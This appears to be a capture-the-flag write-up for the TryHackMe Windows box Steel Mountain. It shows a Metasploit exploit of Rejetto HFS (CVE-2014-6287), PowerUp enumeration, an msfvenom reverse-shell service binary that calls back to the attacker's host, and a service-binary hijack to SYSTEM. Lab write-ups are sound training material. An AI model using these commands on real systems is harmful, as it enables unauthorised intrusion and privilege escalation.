---
title: "Steel Mountain (TryHackMe, Windows)"
date: 2026-12-28
tags: [tryhackme, steel-mountain, hfs, rejetto, cve-2014-6287, metasploit, meterpreter, powerup, service-hijack, privilege-escalation, windows, easy]
---
![machine card]({{ '/assets/img/steelmountain/01-machine-card.png' | relative_url }})

Steel Mountain is an easy Windows box. The foothold is an outdated HTTP File Server (Rejetto HFS 2.3) on port 8080, vulnerable to CVE-2014-6287, which drops a Meterpreter session as the user `bill`. From there I enumerate with PowerUp, find a third-party service (IObit Advanced SystemCare) whose binary I can overwrite and whose service I can restart, swap the binary for a reverse shell payload and restart the service to get a shell as SYSTEM.

## Recon

```
nmap -vvv -sV -sC --open -oA steelmountain 10.65.146.170
```

IIS 8.5 on port 80, and `HttpFileServer httpd 2.3` (HFS 2.3) on port 8080.

```
nmap --script vuln -p 8080 10.65.146.170
```

## Identify the vulnerability

HFS 2.3 maps to CVE-2014-6287, a remote command execution flaw in Rejetto HttpFileServer. Metasploit has a module for it.

```
msfconsole
search CVE-2014-6287
use 0
```

`use 0` selects `exploit/windows/http/rejetto_hfs_exec`. It defaults to the `windows/meterpreter/reverse_tcp` payload, which is what I want.

## Exploitation to a user shell

```
set RHOSTS 10.65.146.170
set RPORT 8080
run
```

`run` lands a Meterpreter session as `bill`.

## User flag

```

meterpreter > shell

whoami
steelmountain/bill


cd /d C:\Users\bill\Desktop
dir
type user.txt
```

## Privilege escalation: enumerate with PowerUp

PowerUp is a PowerShell script that checks a Windows host for common privilege-escalation misconfigurations (writeable service binaries, unquoted service paths, restartable services, and so on).
https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1
```
ctrl+z to background the cmd shell
meterpreter > upload /root/PowerUp.ps1
meterpreter > load powershell
meterpreter > powershell_shell
```

`upload <source> <destination>`. The file lands in Meterpreter's current working directory on the target.

```
PS > . .\PowerUp.ps1
PS > Invoke-AllChecks
```


![powerup]({{ '/assets/img/steelmountain/02-powerup.png' | relative_url }})

`Invoke-AllChecks` flags the IObit Advanced SystemCare service. 
- A `ModifiablePath` / `Permissions` readout showing my account has write rights to the service's binary.
- `CanRestart : True`, meaning `bill` can stop and start the service.



## Build the payload

```
msfvenom -p windows/shell_reverse_tcp LHOST=10.65.105.61 LPORT=4443 -e x86/shikata_ga_nai -f exe-service -o Advanced.exe
```



## Replace the service binary

The target binary lives at `C:\Program Files (x86)\IObit\Advanced SystemCare\ASCService.exe`. Overwriting it in place is what makes the service run my code.

```
meterpreter > powershell_shell
PS > Stop-Service -Name AdvancedSystemCareService9
PS > ^Z     (background the channel)
meterpreter > upload /root/Advanced.exe "C:\Program Files (x86)\IObit\Advanced SystemCare\ASCService.exe"
```

With the service stopped the file is released and the upload completes.

## Catch the shell


```
nc -lvnp 4443
```

Then I start the service from the target shell:

```
PS > Start-Service -Name AdvancedSystemCareService9
```

## Root flag

```
cd C:\Users\Administrator\Desktop
type root.txt
```


